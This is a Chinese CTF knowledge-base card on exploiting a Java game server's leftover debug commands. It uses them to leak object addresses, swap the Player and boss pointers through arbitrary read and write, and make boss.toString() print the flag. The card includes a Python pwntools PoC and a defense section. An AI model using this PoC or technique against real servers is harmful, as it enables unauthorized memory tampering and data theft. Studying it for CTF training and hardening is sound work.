---
id: ctf-pwn-java-game-debug-arb-rw-object-pointer-swap-tostring-flag
title: Java 游戏调试命令提供任意读写：`Save` 泄露 Player/boss 栈上对象地址，改写对象字段把两者指针互换，让 boss.toString() 读出 flag
type: scenario
domain: ctf
path: ctf/pwn
technique: java-game-debug-command-arb-rw-object-pointer-swap-tostring
tags:
- pwn
- java
- game
- debug-command
- arbitrary-read-write
- object-pointer
- tostring
- ctf
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-12-21'
updated: '2026-12-21'
verification:
  verified_by: verifier-V1456
  verified_at: '2026-12-21T05:19:24+08:00'
  notes: 已对照原文对应 Java 游戏题节与原文 PoC 核对：DebugSetDataStoreAddress/SetHP/showinfo/Save 命令、Save 返回 d1-d2 两地址、get_addr_data 返回 p32+p32、写 d1+4 完成对调后 showinfo 走 boss.toString() 读 flag；已修正初稿把 t2 误取自 d1+4 的问题（原文 t1=get_addr_data(d1)[4:]、t2=get_addr_data(d2)[4:]，write_data(d1+4, t2-0x100000000)），并同步 staging 草稿；隐藏口令未写入卡片（占位符）。
url: /docs/ctf/pwn/ctf-pwn-java-game-debug-arb-rw-object-pointer-swap-tostring-flag/
draft: false
kb_aliases:
- Java 游戏任意读写
- DebugSetDataStoreAddress 任意地址读写
- SetHP 写 4 字节
- showinfo 读内存
- 交换对象指针拿 flag
- boss.toString 读 flag
---

## 一句话结论

某 Java 游戏服务端保留了调试命令：`DebugSetDataStoreAddress #<addr>` 设定数据存储目标地址，`SetHP #<data>` 往该地址写 4 字节，`showinfo` 读出该地址内容，`Save` 则把 Player 与 boss 对象在栈上的地址打印出来（形如 `d1-d2`）。Java 里无需原生代码执行：直接用任意读写把 d1+4 处的字段改成 d2+4 处的值（d1、d2 为 `Save` 返回的 Player 与 boss 两个对象地址，从而把 Player 与 boss 对调），再 `showinfo` 触发 boss 的 `toString()`，即可让它把 flag 读出来。

## 原理

- **Java 层"任意读写"原语**：调试命令暴露给玩家，等价于 `write32(addr, val)`（`SetHP #<uint32>`）与 `read64(addr)`（`showinfo`）。`DebugShowDataStoreAddress` 打印当前数据存储地址；`DebugSetDataStoreAddress #<十进制地址>` 设定地址，参数以 `#` 前缀的十进制数传入。
- **showinfo 的读数编码**：输出形如 `d1-d2`（两段十进制数），每段加上 0x100000000 再截 32 位后按小端 p32 拼成 8 字节，就是该地址处的两个 32 位字（脚本里 `get_addr_data` 返回 `p32(d1)+p32(d2)`）。
- **Save 泄露栈上对象地址**：`Save` 返回两个地址（`d1-d2` 形式，原文称是 Player 和 boss 在栈上的地址）——Java 对象引用在栈/堆上的地址被直接吐给客户端。
- **互换指针**：对 Save 返回的两个地址各 `get_addr_data` 一次（各返回 8 字节，即两个 32 位小端字）；取 `d2+4` 处的字 `t2 = u32(get_addr_data(d2)[4:])`，再 `write_data(d1+4, t2)` 写入 `d1+4`（原文脚本算了 `t1 = u32(get_addr_data(d1)[4:])` 但未使用，只做这一处覆盖即完成对调；`SetHP #` 传入的是 `t2-0x100000000`，同一 32 位值的有符号写法）——之后 `showinfo` 输出便走 boss 的 `toString()`，读取 flag。
- **前置**：调试命令需要先输入一条隐藏口令命令解锁（口令是从 Java 代码/反编译里找到的一个字符串常量），否则命令不生效。

## 触发条件

- 目标为 Java 实现的游戏/服务端，内置调试命令（SetDataStoreAddress/SetHP/showinfo/Save 等）未在生产禁用；
- 能从 Java 代码（反编译 jar/class 或源码）读出命令格式、隐藏口令与对象字段布局（+4 处字段的含义需结合反编译确认）；
- 服务对 `showinfo` 等命令有回显，且能多次往返交互。

## 利用步骤

1. 反编译/阅读 Java 代码，找到调试命令列表、参数格式（`#` + 十进制数）与解锁口令字符串。
2. 连接服务，先发送隐藏口令命令，看到提示符 `>` 表示已解锁调试模式。
3. 发送 `Save`，解析返回的 `d1-d2` 两个地址（Player 与 boss）。
4. 对 Save 返回的两个地址各做 `get_addr_data`：`DebugSetDataStoreAddress #<addr>` → `showinfo` → 解析输出拼 8 字节；取 `get_addr_data(d2)` 的后 4 字节 `t2`（= d2+4 处的字）。
5. 用 `write_data(d1+4, t2)`：`DebugSetDataStoreAddress #(d1+4)` → `SetHP #(t2-0x100000000)`，把 d1+4 处的字段覆盖为 boss 一侧的值。
6. 发送 `showinfo`，此时输出由 boss 的 `toString()` 产生，读出 flag。

## PoC

```python
def get_addr_data(addr):
    se('DebugSetDataStoreAddress #' + str(addr)); ru('>')
    se('showinfo'); data = ru('\n')
    idx = data[1:].index('-')
    d1 = (int(data[:idx + 1]) + 0x100000000) & 0xffffffff
    d2 = (int(data[idx + 2:]) + 0x100000000) & 0xffffffff
    ru('>')
    return p32(d1) + p32(d2)

def write_data(addr, data):
    se('DebugSetDataStoreAddress #' + str(addr)); ru('>')
    se('SetHP #' + str(data)); ru('>')

# 1) 解锁调试命令
se('<hidden-debug-password>'); ru('>')
# 2) Save 泄露 Player 与 boss 的栈上地址 d1、d2
se('Save'); data = ru('\n')        # 解析出 d1、d2（d1-d2 形式）
# 3) 读 d2+4 处的字 t2（原文：t1=u32(get_addr_data(d1)[4:])、t2=u32(get_addr_data(d2)[4:])）
t2 = u32(get_addr_data(d2)[4:])
# 4) 把 d1+4 处的字段覆盖为 t2（原文：write_data(d1+4, t2-0x100000000)）
write_data(d1 + 4, t2 - 0x100000000)
# 5) showinfo -> boss.toString() 输出 flag
se('showinfo')
p.interactive()
```

（`se`=sendline、`ru`=recvuntil；口令与地址按实际目标替换。）

## 变体与关联

- 关联：[[binary-pwn-sandbox-escape-java-policy-single-equals-home-policy-self-grant]]（Java 层安全机制失配类手法）；
- 关联：[[ctf-pwn-adjacent-talks-gestures-function-pointer-overflow-gift]]、[[ctf-pwn-double-free-funcptr-table-freehook]]（C/C++ 中"改指针/函数表让原逻辑替你读 flag"的同类思路）。
- 变体：若有任意读写但找不到 toString 读 flag 的对象，可循同一思路改业务字段（余额、权限标志、字符串长度/指针）或改 `String.value` 指针指向 flag 内存。
- 边界：依赖对象布局与字段偏移（需从反编译确认）；不同 JVM 对象头长度会改变偏移；调试命令可能只在特定模式下接受口令。

## 检测与防御

- 生产环境移除调试/后门命令（SetHP、DebugSetDataStoreAddress、showinfo、Save 等），只保留在本地开发构建。
- 若必须保留，限制来源 IP、加认证口令、对命令参数做白名单/范围校验（地址必须在合法数据存储区内）。
- 代码审计：搜索反射式内存访问（`Unsafe`、`VarHandle`）与"按客户端给的地址读写"的方法；对游戏协议做命令级鉴权。
